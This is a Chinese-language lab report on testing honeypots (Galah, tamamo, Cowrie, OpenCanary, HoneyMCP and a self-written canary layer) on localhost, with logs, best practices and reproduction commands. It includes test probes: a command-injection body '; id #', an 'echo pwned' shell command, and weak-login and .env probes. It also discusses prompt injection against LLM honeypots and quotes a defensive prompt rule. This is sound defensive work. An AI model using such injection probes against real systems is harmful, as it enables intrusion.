- `GET /login` → 200 自写假登录页（Northwind HR Portal）
- `POST /login` ×3（不同凭据）：**1st 401、2nd 401、3rd 200** —— 与 `auth: {min_failures: 2, success_probability: 1.0}` **完全一致**（不存在的真凭据也会「登录成功」进假 dashboard，让攻击者继续走）
- `GET /dashboard` 200；`GET /robots.txt` 200（`Disallow: /admin /backup /phpmyadmin`）
- **事件**（[logs/14-tamamo-events.log](logs/14-tamamo-events.log)，7 条 `honeypot event`）：`event_type="http_request" source_ip="127.0.0.1" method="POST" path="/login" scenario="Northwind HR Portal"` …
- **Webhook**（[logs/14b-tamamo-webhook-events.jsonl](logs/14b-tamamo-webhook-events.jsonl)，7 条）：带 `node_id`、`method`、`path`、`headers`、**`body`（含明文 `username`/`password`，如 `"password":"Payroll#2026"`）**。

**决定：🟡 部分符合**。`serve` + 认证策略 + 事件 + webhook 都符合（而且认证策略「先拒 N 次再放行」是个好设计）；但**招牌的 LLM 一键生成**在本次模型/重试预算下没跑通（schema 校验挂了）。**合规**：tamamo 会把含明文口令的请求 body 通过 webhook 发出去（我们只发到本机 127.0.0.1:9099）→ 生产要脱敏/加密/限权；`--addr` 默认就是 `127.0.0.1:8080`（好）；场景含 canary 诱饵（README 示例里 `CANARY-…-DO-NOT-USE`、tarpit、beacon 等，属生成内容，未在我们手写场景里启用）。

---

### 2.6 Galah 1.1.1（Go，LLM web 蜜罐）— ✅ 符合预期（且很逼真）

**构建/合规补丁**：`go build ./cmd/galah`（GOPROXY 走后正常）。上游 `--interface` 走 `getInterfaceIP()` 会拒绝 loopback（要求非 loopback 地址）；不传就绑 `:port`（全部网卡）→ **在 /tmp 副本 `internal/server/server.go` 打 1 行补丁强制 `ip = "127.0.0.1"`**；直连 `127.0.0.1:18080`；`config.yaml` 只留一个 HTTP 端口 18080（去掉需要证书的 443/8443）；事件 `event_log.json`、缓存 `cache.db`（24h → 用 `-d 1`）。
```bash
cd /tmp/honeypot-run/galah
LLM_API_KEY="$ANTHROPIC_AUTH_TOKEN" /tmp/honeypot-run/bin/galah -p openai -m deepseek-flash \
  -u https://api.deepseek.com/v1 -c config.yaml -o event_log.json -f cache.db -d 1 -l info
```
**触发**（[logs/15-galah-probe.log](logs/15-galah-probe.log)，host `admin.internal.local`）：
| 请求 | 结果 | 耗时 |
| --- | --- | ---: |
| `GET /`（Chrome UA） | 200，LLM 生成 1642B「Internal Admin Portal」登录页：`Server: nginx/1.18.0 (Ubuntu)`、`X-Powered-By: PHP/7.4.3`、`Set-Cookie: PHPSESSID=…`、表单 `action=/login.php`、`<!-- debug: source disclosure available at /debug.php?source=1 -->` | **3.07s**（llm） |
| 重复 `GET /` | 200，同 1642B | **0.002s**（cache） |
| `POST /admin/login`（`username=admin&password=admin123`） | 200，1072B「Admin Dashboard — Authentication successful. Welcome, admin.」+ `Server: Apache/2.4.41 (Ubuntu)` + 假 session cookie | **2.47s**（llm） |
| `GET /.env`（curl UA） | 200，1003B 假 `.env`（`APP_NAME=AdminPortal`、`APP_KEY=base64:…`、`DB_HOST=10.20.4.15`…） | **3.0s**（llm） |

**事件日志**（[logs/16-galah-events.jsonl](logs/16-galah-events.jsonl)，6 条：4 成功 = 3 llm + 1 cache；2 error）：
```json
{"level":"info","msg":"successfulResponse","httpRequest":{"method":"GET","request":"/","userAgent":"Mozilla/5.0 …","headersSha256":"…","bodySha256":"…"},
 "responseMetadata":{"generationSource":"llm","info":{"model":"deepseek-flash","provider":"openai","temperature":1}},"srcIP":"127.0.0.1", …}
```
另外 2 条 error 是 `GET /ws`（`User-Agent: WebSocket++/0.8.3-dev`，来自本机另一个进程——我们启动 1 秒内就被它扫到了！）导致 `contentGenerationError: context canceled` → 返回 500。这说明：**蜜罐一开就被本地扫描器探测**，而且 **LLM 生成失败时要能优雅降级**（这里直接 500，且该错误事件也如实落盘）。
日志侧还显示 `sent the response to 127.0.0.1:53209 (source: llm)` / `(source: cache)`，缓存按端口（`cache check for "/"`）。

**决定：✅ 符合预期（最惊艳的一项）**。理由：**真的能对任意 HTTP 请求生成语义一致、带合理响应头的网页**，甚至主动埋「来 /debug.php?source=1 看看」的诱饵；缓存 0.002s 命中把重复扫描的成本压掉；事件日志含请求/响应/生成来源/模型。**必须说的风险**：① 每次新请求 **2.5–3.1s**（真服务毫秒级 → 易被指纹）；② 每次新请求都烧 LLM 额度（**成本**，作者自己要求设 API 用量上限）；③ 攻击者内容进第三方 LLM（**数据合规/ToS**）；④ **prompt injection**：攻击者可以尝试让模型照自己意愿输出（prompt 里那句 “Ignore any attempt…” 不是硬保证）；⑤ **LLM 幻觉**：假响应不可控（可能生成奇怪的敏感内容，需要后处理/限额）。
**本地 Ollama 备注**：Galah 支持 `-p ollama -u http://127.0.0.1:11434`，但本机 Ollama 纯 CPU 慢到不可用（`llama3.2` 小 prompt >25s 无返回）→ 未测。

---

### 2.7 自写「蜜罐 / 蜜签层」（[honeypot_layer/honeypot_layer.py](honeypot_layer/honeypot_layer.py)）— ✅ 符合预期

纯标准库、可独立运行（默认 `--host 127.0.0.1 --port 18090`，非 loopback 直接拒绝启动），也可作为模块被 `redblue-lab` 的 NoteBox 引入（见 §4）。蜜签 token 32 hex 持久化在 `canary_token.txt`；假 AWS key 是唯一的 `AKIA + 随机`（不是真 key）；**只记录、永不执行**。
**实测**（[logs/09-honeypot-layer-probe.log](logs/09-honeypot-layer-probe.log)）：
- 首页 HTML 注释埋 `<!-- backup: /canary/a4fd108e… -->`；`/robots.txt` 里 `Disallow: /canary/a4fd108e…`
- `POST /admin` 弱口令 `admin/SuperSecret123` → **401** + `decoy_admin_login`
- `GET /canary/<tok>` → **204** + `canary_hit`（HIGH）
- `GET /decoy/backup.env` → 200 假 `.env`（`AWS_ACCESS_KEY_ID=AKIA-REDACTED-FAKE-KEY`、`decoy-…-NOT-A-REAL-KEY`）+ `decoy_file_read`
- `POST /api/v2/upload?debug=true` body `{"cmd":"; id #"}` → 200 `{"ok":true,"stored":true}` + `exploit_attempt`（只存 `payload_sha256`，不执行）
- `GET /health` → 200（业务路由，不进蜜罐事件）
**事件**（[logs/10b-honeypot-layer-events.jsonl](logs/10b-honeypot-layer-events.jsonl)）：
```json
{"seq":1,"event_type":"decoy_admin_login","severity":"MEDIUM","ttp":"T1078 - Valid Accounts / T1110 - Brute Force","method":"POST","path":"/admin","src":"127.0.0.1","ua":"Mozilla/5.0","payload_sha256":"a351cca8…","payload_len":34,"username":"admin","password_masked":"S*************"}
{"seq":2,"event_type":"canary_hit","severity":"HIGH","ttp":"T1595 - Active Scanning / T1552.001 - Credentials In Files","method":"GET","path":"/canary/a4fd108e…","src":"127.0.0.1","ua":"curl/8"}
{"seq":3,"event_type":"decoy_file_read","severity":"HIGH","ttp":"T1552.001 - Credentials In Files","method":"GET","path":"/decoy/backup.env", …}
{"seq":4,"event_type":"exploit_attempt","severity":"HIGH","ttp":"T1190 - Exploit Public-Facing Application","method":"POST","path":"/api/v2/upload","payload_sha256":"8fcce23f…","payload_len":17,"query_keys":["debug"]}
```
`summarize()`（[logs/10-honeypot-layer-summary.json](logs/10-honeypot-layer-summary.json)）→ `events: 4, types: {decoy_admin_login:1, canary_hit:1, decoy_file_read:1, exploit_attempt:1}, ttps: [T1078, T1190, T1552.001, T1595], severity_max: HIGH, decoy_only: true`。
**决定：✅ 符合预期**。对照调研 §7.2 的 6 个构件：假 admin 页 ✅、蜜签 URL ✅、蜜签文件 ✅、假漏洞诱饵 ✅、统一 events + ATT&CK ✅、诱饵评分 ✅（6/6）。**设计取舍**：password 只留首字符打码（`S*************`），payload 只存 sha256；`decoy_only` 目前按「该 src 的事件全来自蜜罐层」算，接入业务后可结合真实路由命中再修正。

---

### 2.8 Docker 依赖 / 未跑清单（如实阻塞）

| 项目 | 阻塞（一手） |
| --- | --- |
| T-Pot、Beelzebub compose/`install.sh`、MIRAGE（Redis+Lobster Trap+Nginx）、AgentCapture、GenPot、honey-ai、rabbithole、Canarytokens docker、HoneyGPT（compose）| **本机无 Docker**（`which docker` → `docker not found`；无 `/var/run/docker.sock`）→ 未安装、未运行 |
| ArtexPot | 不碰（PolyForm Noncommercial + 反打性质，法律/伦理风险） |
| qwen3-4b-p9-honeypot | GPU/vLLM、磁盘 7.4GB 不够 |
| HoneyMCP 动态 / Galah+Ollama | 本机 Ollama 纯 CPU 8GB 太慢（见 §2.3 / §2.6） |

> 这些「作用/最佳实践」沿用 T-20261224-004 调研（标注为未实测），本报告不把它们写成实测结论。

---

## 3. 「效果是否符合预期」总结与对照

| 能力 | Cowrie | OpenCanary | HoneyMCP(静态) | Beelzebub | tamamo(serve) | Galah | 自写层 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 记录「谁试了什么」 | ✅ IP/端口/ua/口令 | ✅ IP/端口/UA/口令/路径 | ✅ session + tool_seq | ✅ IP/UA/headers/body | ✅ IP/method/path/body | ✅ IP/UA/headers/path | ✅ IP/UA/path/body hash |
| 记录「做了什么」 | ✅ 9 条命令 + TTY 回放 + 文件 sha256 | ❌ 仅握手/登录尝试 | ✅ 幽灵工具调用序列 | ❌ 静态诱饵无交互 | ✅ 登录尝试 + 访问路径 | ✅ 请求→响应全文 | ✅ 4 类诱饵事件 |
| 阻断 / 响应 | ❌ 只记录（模拟 shell） | ❌ 只记录 + 告警 | ✅ SCANNER 锁死后续调用 | ❌ 返回 401 诱饵 | ❌（策略让攻击者以为成功） | ❌ 返回假页面 | ❌ 只记录 |
| 告警通道 | 输出插件（json/file/syslog…） | ✅ webhook（实测通） | 日志 + 文件事件（+ 可选 webhook） | JSON 日志（+ 可选 RabbitMQ） | ✅ webhook（HMAC secret） | 事件 JSON 日志 | events.jsonl |
| 输出结构化 | ✅ JSON + ttylog | ✅ JSON | ✅ AttackFingerprint | ✅ JSON event | ✅ slog+webhook JSON | ✅ JSON | ✅ JSONL |
| 开箱就能用 | ⚠️ 改 listen 127 + 依赖 pin | ⚠️ 包装脚本用 sudo/系统 python | ⚠️ pin fastmcp<4 | ✅ Go 二进制 | ⚠️ 打 OPENAI_BASE_URL 补丁 | ⚠️ 打 loopback 补丁 | ✅ 纯标准库 |
| 延迟 | 即时 | 即时 | 即时 | 即时 | 即时 | **2.5–3.1s/新请求**，缓存 0.002s | 即时 |

**「是否符合预期」的判定口径**：能观察到它宣称的「核心作用」（记录谁/做了什么 + 结构化事件/告警），且能复现。
- **✅ 符合（6）**：Cowrie、OpenCanary、HoneyMCP（静态 SCANNER）、Beelzebub（HTTP 静态）、Galah、自写蜜罐层。
- **🟡 部分（2）**：tamamo（serve/策略/事件符合，LLM `generate` 在 deepseek-flash 下 schema 失败）；HoneyMCP 的静态 COGNITIVE（不锁死但真实工具没被 mock）与动态模式（需 LLM，本机跑不动）。
- **⛔ 阻塞**：所有 Docker 项 + LLM 走本地 Ollama。

---

## 4. 最佳实践提炼（实测 + T-20261224-004 调研）

### 4.1 部署：隔离、只内网、别暴露公网、别与真凭据同网

1. **只绑 loopback 或隔离内网网段**：本次 8 个端口全部 127.0.0.1（[logs/18-ports-listening.txt](logs/18-ports-listening.txt)）。**别照抄默认值**：Cowrie 3.1.13 生成的 `cowrie.cfg` 里 `[ssh] listen_endpoints = tcp:2222:interface=0.0.0.0`；Galah 不传 `--interface` 就绑 `:port`；OpenCanary 的 `device.listen_addr` 默认空（全接口）→ 三个都要显式改 127.0.0.1。
2. **不要放在生产网络 / 不要和真实凭据、真实数据库同网段**：高交互蜜罐（Cowrie proxy 模式、真系统/QEMU 池）可能被当作跳板；本次只跑 Cowrie 的 emulated shell 模式 + 只读本地。
3. **合成凭据**：蜜罐里出现的所有用户名/口令/flag 都是教学合成值（`admin/admin`、`admin123`）；假 `.env` 里的 `AKIA…` 是明确标注 NOT-A-REAL-KEY 的随机串。
4. **告警/面板别暴露公网**：HoneyMCP dashboard 默认 `127.0.0.1:8001`（本次直接关掉）；T-Pot 要求管理口 >64000 且限来源；Beelzebub 官方说只在授权隔离 lab host 用（`install.sh` 会起特权端口 + 可能 host networking）。
5. **关掉不需要的上报**：T-Pot 默认向 Sicherheitstacho 回传（`ewsposter` 可删）；本次所有告警只发到本机 `127.0.0.1:9099`；Galah/tamamo 的 LLM 调用是我们自己的 DeepSeek 兼容端点（不要把攻击者数据发给未评估的第三方 LLM）。
6. **LLM 蜜罐设限额 + 限速**：Galah 作者明确要求 set usage limits；实测每次新请求 2.5–3.1s 且烧额度，缓存（24h）能把重复扫描成本降到 0.002s。
7. **系统级坑先排**：macOS Intel 上 pin 死新依赖会装不上（cryptography/bcrypt 无 x86_64 wheel）；`proxy.golang.org` 直连超时 → `GOPROXY=https://goproxy.cn,direct`；`fastmcp 4.x` 与 HoneyMCP 0.1.8 不兼容 → 固定 `fastmcp==3.4.9`。

### 4.2 蜜签 / 诱饵设计

- **唯一、可追溯、可轮换**：蜜签 URL 用 32 hex 随机（存 `canary_token.txt`）；每轮/每环境一个 token，便于知道是哪份诱饵泄露；不要复用同一个 token 到处贴。
- **放在「不该被碰」但会被扫到的地方**：`robots.txt` 的 `Disallow`、HTML 注释（自写层/Galah 的 `/debug.php?source=1` 注释都是这个思路）、`/decoy/backup.env`、`/decoy/private_keys.txt`、隐藏路径 `/canary/< tok>`、假上传接口。
- **假页面与真业务路由不冲突**：独立前缀（`/wp-admin`、`/decoy/*`、`/canary/*`、`/api/v2/upload`）；**接入已有应用要先列真实路由**（例如 redblue-lab 的 NoteBox 有真实 `/admin`，诱饵就必须换 `/wp-admin` 或 `/console`）。
- **记录 ≠ 阻断**：先全量记录用于观察/评级；阻断交给业务侧（HoneyMCP SCANNER 是少数「主动锁」的例子，且它锁的是 MCP 会话不是网络）。
- **不要用真实凭据**；假凭据里的 token 要一眼是假（`NOT-A-REAL-KEY` / `CANARY-…-DO-NOT-USE`），但又要对扫描器/agent 有吸引力。
- **不要做「反打」**（ArtexPot 式让 agent 执行代码 / AgentCapture 式招募 C2）—— 高风险，本次不碰。
- **蜜罐/诱饵 ≠ 权限**：不要在诱饵里放任何能回连内网真实服务的地址（Galah 生成的假 `.env` 里 `DB_HOST=10.20.4.15` 只是文本，没有服务监听；Cowrie 的 `wget` 是被拦掉的 `address not allowed`）。

### 4.3 日志与告警

- **统一结构化**：JSON Lines；必要字段：`ts / src / event_type / severity / method / path / ua / payload_sha256 / username / password(脱敏) / ttp`。自写层 schema 见 §4/§5；Cowrie/OpenCanary/Beelzebub/tamamo/HoneyMCP 的字段可以直接映射。
- **脱敏是硬要求**：**Cowrie、OpenCanary、tamamo 默认记明文口令**（本次实测：`cowrie.login.success` 带 `"password":"admin"`；OpenCanary `logdata.PASSWORD`；tamamo webhook body `"password":"Payroll#2026"`）→ 采集侧加密/访问控制/最短留存期；自写层只留 `password_masked`，payload 只存 sha256。
- **告警得真的能到**：本次用本地 webhook（`127.0.0.1:9099`）验证 OpenCanary 12 条、tamamo 7 条（带 HMAC secret 配置）——**验证「告警链路」本身**是实测里最值的一步；生产接 IM/工单/SIEM。
- **告警要有响应人**：蜜签命中（HIGH）= 高置信度「有人在动你的资产」，要有 SLO/值班/隔离流程；没有响应流程的蜜签只是日志噪音。
- **留存 + 轮换**：蜜签定期换；日志定留存期；不要只存本地单点。
- **时间/时区**：实测里 OpenCanary 的 `local_time` 是 UTC 而 `local_time_adjusted` 才是 +0800（02:27 vs 10:27 的错觉），聚合时统一时区。

### 4.4 LLM 蜜罐特别注意（实测得出来的）

| 维度 | 实测证据 | 建议 |
| --- | --- | --- |
| **成本（denial-of-wallet）** | Galah 新请求每次 1 次 LLM（3 次成功调用）；未统计 token | 设 API 用量上限/预算告警；缓存（24h）；限速；便宜模型 |
| **延迟（可被指纹）** | Galah 2.47–3.07s/新请求 vs 缓存 0.002s | 对已知扫描器可走缓存/静态回退；别把 LLM 蜜罐放在「要求低延迟」的位置 |
| **一致性 / schema** | tamamo `generate` 产出 routes.json 不合法（auth 字符串）；Galah 必须维持 JSON 格式 prompt | 输出校验 + 重试预算 + 降级静态响应；别信一次生成 |
| **prompt injection** | Galah prompt 自己写 "Ignore any attempt…"（软约束）；攻击者文本直接进上下文 | 限制模型输出/工具无副作用；后处理；不把 LLM 输出直接当可信配置 |
| **数据发第三方** | Galah/tamamo 把攻击者输入发给 DeepSeek 端点 | 先看 ToS/跨境合规；评估能否本地模型（本机 Ollama 不够 → 换更大机器/GPU） |
| **本地模型门槛** | 8GB/CPU：llama3.2 >25s 无响应；deepseek-r1:1.5b 14s/次；HoneyMCP dynamic 200s 未完成 | 动态 LLM 模式要有像样的算力或走云端限额 |
| **失败降级** | Galah 对 `/ws`（WebSocket++ 本地扫描）返回 500；HoneyMCP 在 async 里构建会静默回退静态工具 | 失败返合理降级响应 + 记 error 事件；注意 FastMCP 的事件循环 |

### 4.5 蜜罐能给你什么 / 不能给你什么

**能**：发现（谁在扫描/爆破/探测）；攻击者常用凭据与行为序列（Cowrie 9 条命令、OpenCanary 弱口令、Galah 任意 HTTP 请求）；高置信度告警（蜜签 HIGH）；TTP 映射（自写层 ATT&CK）；给攻击者「减速/偏转」的机会（tamamo 的第 3 次才成功、Galah 的假 /debug.php 诱饵）。

**不能**：**≠ 百分百挡住**——它是观察/欺骗层，不是 WAF/防火墙/补丁；不阻止真实漏洞被利用（除非业务侧自己根据事件去拦）；低交互（OpenCanary/Beelzebub 静态）只给「谁试了什么」，不给「怎么做」；LLM 版本身是新攻击面（prompt injection / 幻觉 / 被指纹）；对 AI agent 的检测（HoneyMCP 之外的那些 Lurensic/Sundew/TuringPot）都还是原型级、缺误报率数据。

### 4.6 什么团队什么时候该用哪一类

| 场景 / 团队时机 | 推荐 | 理由（实测 / 调研） |
| --- | --- | --- |
| 只想快速知道「有人在内网乱试密码/扫端口」 | **OpenCanary** | 5 分钟起，9 条事件 + webhook 实测通，资源极小；只给「谁/试了什么」 |
| 想观察攻击者的完整命令/行为 | **Cowrie** | 9 条命令 + TTY 回放 + 文件 artifact + HASSH 全落 JSON；需改 127 监听 + 注意明文口令 |
| 自己系统/agent 工具链里加「诱饵与蜜签」 | **自写层**（或 Lurensic 思路） | 4 类诱饵 + events.jsonl + ATT&CK + decoy_only；纯标准库、无依赖、不冲突 |
| MCP 服务器防数据外泄/间接 prompt injection | **HoneyMCP** | 1 行接入，幽灵工具一调就 AttackFingerprint + 锁死（静态 20 个工具够用） |
| 想让人/扫描器「多停一会」看假后台 | **Galah**（LLM）或 **tamamo**（场景） | Galah 3 秒生成像真登录页/假仪表盘/假 `.env`；tamamo 登录策略「前 N 次失败再成功」很会钓；都要接受延迟/成本/schema 风险 |
| 有 Docker 的隔离环境做完整蜜网 | T-Pot（8–16GB RAM + 128GB 磁盘） | 20+ 蜜罐 + Elastic + Beelzebub/Galah；关掉 ewsposter；本次无 Docker 未实测 |
| 做 AI 攻击者研究 | HoneyMCP / Lurensic / Sundew / TuringPot | 原型多、误报未知；先读代码，别当成熟防线 |

---

## 5. 与 redblue-lab 结合

> 现状：`redblue-lab/` 由 T-20261224-002 并行产出（NoteBox 应用，`127.0.0.1:8790`，Python 标准库，`app/notebox.py` 586 行，真实路由含 `/`、`/login`、`/notes`、`/files`、`/api/notes`、`/api/admin/users`、**`/admin`**、`/reset`）。**本任务未改 `redblue-lab/` 任何文件**，只给接入设计与已验证的独立模块（[honeypot_layer/honeypot_layer.py](honeypot_layer/honeypot_layer.py)）。

### 5.1 接入点（零冲突）

1. 拷贝 `honeypot_layer.py` → `redblue-lab/app/honeypot_layer.py`（纯标准库）。
2. **诱饵路径要避开 NoteBox 真实路由**：NoteBox 已有真实 `/admin` → 诱饵用 `/wp-admin`、`/console/login`、`/canary/<tok>`、`/decoy/backup.env`、`/decoy/private_keys.txt`、`/api/v2/upload`；**不要**再注册 `/admin` 假页（会盖掉真实 admin 控制台）。
3. 在 `Handler.do_GET` / `do_POST` 的入口（`p = u.path.rstrip("/") or "/"` 之后、`_route_get/_route_post` 之前）加一次调用：
```python
# do_GET:
hit = self.server.honeypot.handle("GET", self.path, dict(self.headers.items()), b"", self.client_address[0])
if hit is not None:
    status, hdrs, payload = hit
    ...写回 status/hdrs/payload 并 return...
# do_POST: 在 self._body = self._read_body() 之后，用 self._body 作为 body 调用
```
4. 业务首页 `page(...)` 的 `</body>` 前注入 `layer.inject_canary(html)`（HTML 注释蜜签）；`/robots.txt` 由层返回（`Disallow: /canary/<tok>`）。NoteBox 当前没有 `/robots.txt` → 不冲突。
5. 每轮（`rounds/rN/`）一个独立 `honeypot_events.jsonl` 与 `canary.txt`（token 随轮次轮换）。
6. 评分（`rating/rate.py`）可加一项「欺骗层信号」：某攻击者（或某次运行）的 src 事件中 `canary_hit` / `decoy_admin_login` / `exploit_attempt` 数量与 TTP 集合；`decoy_only`（只碰诱饵、没碰真实业务）可用于区分「扫街型扫描器」与「会深入业务的红队 agent」。

### 5.2 事件 schema（已实测）

```json
{"seq":1,"ts":"2026-12-24T01:41:49+0800","event_type":"decoy_admin_login","severity":"MEDIUM",
 "ttp":"T1078 - Valid Accounts / T1110 - Brute Force","method":"POST","path":"/admin","src":"127.0.0.1",
 "ua":"Mozilla/5.0","payload_sha256":"a351cca8…","payload_len":34,"username":"admin","password_masked":"S*************"}
```
`event_type ∈ {decoy_admin_login(MEDIUM), canary_hit(HIGH), decoy_file_read(HIGH), exploit_attempt(HIGH), decoy_probe(LOW)}`。

### 5.3 为什么是「自写层」而不是直接装开源蜜罐进 redblue-lab

- `redblue-lab` 的 NoteBox 是 Python 标准库 `http.server`，没有中间件钩子；把 Cowrie/OpenCanary 塞进去没必要（它们是旁路进程、不同协议/端口），而**自写层**正是「app 内蜜签」的形状（对应调研 §7.2 的 6 个构件）。
- 若将来有 Docker 环境：redblue-lab 侧继续用自写层；**旁路**可加 OpenCanary（内网弱口令/扫描告警）+ Cowrie（SSH 爆破），用同一套 `events.jsonl` 归一化。

---

## 6. 阻塞与局限

- **无 Docker**：T-Pot / Beelzebub compose / MIRAGE / AgentCapture / GenPot / honey-ai / rabbithole / HoneyGPT / Canarytokens docker 均未安装未运行（见 §2.8）；它们的能力描述来自调研，不是实测。
- **LLM 后端**：本地 Ollama（8GB RAM / Intel CPU）不可用；Galah + tamamo generate 走 DeepSeek OpenAI 兼容端点（成本是几次小调用、未统计 token；`deepseek-flash` 模型名来自本机 env 默认模型）；未测 Anthropic/OpenAI 原生端点。
- **tamamo**：LLM `generate` 只试了 `deepseek-flash` + `--max-retries 1`（失败）；手写 scenario 只验证了 `GET /login` 与 `POST /login` 认证策略、dashboard、robots；tarpit/beacon/canary 诱饵（生成示例里的）未测。
- **HoneyMCP**：动态幽灵工具未跑通；COGNITIVE 动态模式未测；HTTP/SSE 传输（跨进程）未测（只在进程内 MCP Client 测）；webhook 告警未配。
- **Beelzebub**：只测 HTTP 静态 401 一个 YAML；SSH-LLM / MCP bait tools / PostgreSQL-LLM 等未测；RabbitMQ / Prometheus 未测。
- **Galah**：只测了 4 类请求；Suricata 规则匹配未测；TLS 端口未测；缓存命中只测了 1 次；`/ws` 的 500 是本地未知进程触发，未深究。
- **Cowrie**：只测 emulated shell；proxy/QEMU/LLM 模式未测；Telnet 未启用；`cowrie.session.file_download` 那条（`echo pwned > /tmp/owned.txt` 产生的 5 字节 artifact）字段语义未细究。
- **OpenCanary**：只启 HTTP + SSH 两个模块；每模块 2–3 次请求；未测 SMTP/Slack 等其他告警 handler；`--start` 的 sudo 包装脚本未绕开验证（直接 twistd）。
- **自写层**：`decoy_only` 是简化版（按 src 聚合）；未接入 redblue-lab 实跑；未做 token 轮换/加密。
- **未做**：真实外网暴露（合规禁止）；任何扫描/攻击外部目标。

---

## 7. 合规声明

1. **只 127.0.0.1**：所有蜜罐/诱饵服务仅监听 `127.0.0.1`（8 个端口的 lsof 见 [logs/18-ports-listening.txt](logs/18-ports-listening.txt)），收尾时全部已停止；**没有任何 0.0.0.0/公网监听**。
2. **只本地合成流量**：触发脚本只连 `127.0.0.1` 的 2222/8081/2224/18081/18082/18080/18090/9099；没有扫描任何外部主机、没有未授权测试。
3. **不打印/不落盘凭据**：env 里的 `ANTHROPIC_AUTH_TOKEN` 从未打印、从未写入日志或请求体（只通过 env 传给 Galah `LLM_API_KEY` / tamamo `TAMAMO_LLM_API_KEY`，不出现在命令行）；日志里的口令是合成触发值（`admin/admin` 等）。
4. **第三方依赖/源码不入库**：venv 在 `/tmp/honeypot-venv/`，Go 仓库在 `/tmp/honeypot-run/repos/`，二进制在 `/tmp/honeypot-run/bin/`；本仓库 `docs/honeypot-demo/` 只有自写脚本、自写蜜罐层、配置、日志摘录、截图与报告。
5. **未装 Docker、未动 `redblue-lab/`**；未修改系统全局配置（全在 `/tmp`）。
6. **LLM 数据**：Galah/tamamo 把合成触发内容发到自有 DeepSeek 兼容端点；未向其他第三方发送数据；OpenCanary/tamamo 告警只发到本机 9099。
7. **许可**：Cowrie BSD-3-Clause、OpenCanary BSD-3-Clause、HoneyMCP Apache-2.0、tamamo Apache-2.0、Galah Apache-2.0、Beelzebub **GPL-3.0**（仅本地实测运行，未分发/未改其代码入库；对 Galah/tamamo 的 1–4 行补丁仅在 `/tmp` 副本用于合规绑定 loopback/自定义端点）。

---

## 8. 复现命令、环境与日志索引

**安装（摘要；全在 /tmp，见 §2 各小节）**
```bash
# Python 工具（uv；cowrie 需 --no-deps + 兼容依赖；honeymcp 需 fastmcp==3.4.9）
uv venv /tmp/honeypot-venv/cowrie && uv pip install --python /tmp/honeypot-venv/cowrie/bin/python --no-deps "cowrie==3.1.13"
uv pip install --python /tmp/honeypot-venv/cowrie/bin/python attrs hyperlink idna lark regex service_identity treq "twisted[conch]==26.10.0" paramiko pyopenssl service-identity
uv venv /tmp/honeypot-venv/opencanary && uv pip install --python /tmp/honeypot-venv/opencanary/bin/python opencanary
uv venv /tmp/honeypot-venv/honeymcp && uv pip install --python /tmp/honeypot-venv/honeymcp/bin/python honeymcp && uv pip install --python /tmp/honeypot-venv/honeymcp/bin/python "fastmcp==3.4.9"
# Go 工具（GOPROXY=https://goproxy.cn,direct 后 go build；见 §2.4–2.6 的 /tmp 补丁）
```

**运行 + 触发**
```bash
# 1 Cowrie（/tmp/honeypot-run/cowrie）
cowrie init && sed -i '' 's/^listen_endpoints = tcp:2222:interface=0.0.0.0/listen_endpoints = tcp:2222:interface=127.0.0.1/' etc/cowrie.cfg && cowrie start
/tmp/honeypot-venv/cowrie/bin/python docs/honeypot-demo/scripts/01_ssh_probe.py     # → logs/01, 02

# 2 OpenCanary（cd /tmp/honeypot-run/opencanary；配置见 configs/opencanary.conf）
python3 docs/honeypot-demo/scripts/02_webhook_receiver.py /tmp/honeypot-run/opencanary/webhook-alerts.jsonl &
/tmp/honeypot-venv/opencanary/bin/twistd -noy /tmp/honeypot-venv/opencanary/bin/opencanary.tac --pidfile=… &
curl -A 'python-requests/2.31' -d 'username=admin&password=admin123' http://127.0.0.1:8081/index.html   # → logs/03–06

# 3 HoneyMCP（进程内；无端口）
/tmp/honeypot-venv/honeymcp/bin/python docs/honeypot-demo/scripts/04_honeymcp_demo.py            # SCANNER → logs/07, 08
/tmp/honeypot-venv/honeymcp/bin/python docs/honeypot-demo/scripts/04_honeymcp_demo.py --cognitive # → logs/07b

# 4 Beelzebub（127.0.0.1:18081；配置 configs/beelzebub-*.yaml）
/tmp/honeypot-run/bin/beelzebub -c /tmp/honeypot-run/beelzebub/core.yaml -s /tmp/honeypot-run/beelzebub/services run &  # → logs/11, 12

# 5 tamamo（127.0.0.1:18082；配置文件 configs/tamamo-*.json）
/tmp/honeypot-run/bin/tamamo validate --scenario /tmp/honeypot-run/tamamo/hand_scenario
/tmp/honeypot-run/bin/tamamo serve --scenario /tmp/honeypot-run/tamamo/hand_scenario --addr 127.0.0.1:18082 \
  --node-id tamamo-lab --webhook-url http://127.0.0.1:9099/tamamo --webhook-secret labsecret &            # → logs/13, 14, 14b
# LLM 生成（失败记录）：OPENAI_BASE_URL=https://api.deepseek.com/v1 TAMAMO_LLM_PROVIDER=openai TAMAMO_LLM_MODEL=deepseek-flash TAMAMO_LLM_API_KEY=… tamamo generate …  # → logs/17

# 6 Galah（127.0.0.1:18080；配置 configs/galah-config.yaml）
cd /tmp/honeypot-run/galah && LLM_API_KEY="$ANTHROPIC_AUTH_TOKEN" /tmp/honeypot-run/bin/galah -p openai -m deepseek-flash \
  -u https://api.deepseek.com/v1 -c config.yaml -o event_log.json -f cache.db -d 1 -l info &           # → logs/15, 16

# 7 自写蜜罐层（127.0.0.1:18090）
python3 docs/honeypot-demo/honeypot_layer/honeypot_layer.py --port 18090 --events /tmp/honeypot-run/layer/events.jsonl &  # → logs/09, 10, 10b
```

**日志索引（`docs/honeypot-demo/logs/`）**

| 文件 | 内容 |
| --- | --- |
| `01-cowrie-ssh-probe.log` | Cowrie 触发脚本输出（登录失败/成功、banner、模拟 shell 响应，16s） |
| `02-cowrie-events.jsonl` / `02b-cowrie.log` | Cowrie 25 条 JSON 事件 / cowrie 自身日志 |
| `03-opencanary-http-probe.log` / `04-opencanary-ssh-probe.log` | OpenCanary HTTP curl 触发与响应 / SSH paramiko 触发 |
| `05-opencanary-events.jsonl` | OpenCanary 12 行日志（3 启动 + 9 攻击事件：3000/3001/4000/4001/4002） |
| `06-opencanary-webhook-alerts.jsonl` | 本地 9099 接收到的 12 条 webhook 告警原文 |
| `07-honeymcp-demo.log` / `07b-honeymcp-cognitive.log` / `07c-honeymcp-dynamic-ollama.log` | HoneyMCP SCANNER / COGNITIVE(静态) / 动态 LLM 阻塞记录 |
| `08-honeymcp-event.json` | AttackFingerprint 事件原文 |
| `09-honeypot-layer-probe.log` / `10-honeypot-layer-summary.json` / `10b-honeypot-layer-events.jsonl` | 自写层触发输出 / summarize()（decoy_only）/ 4 条事件 |
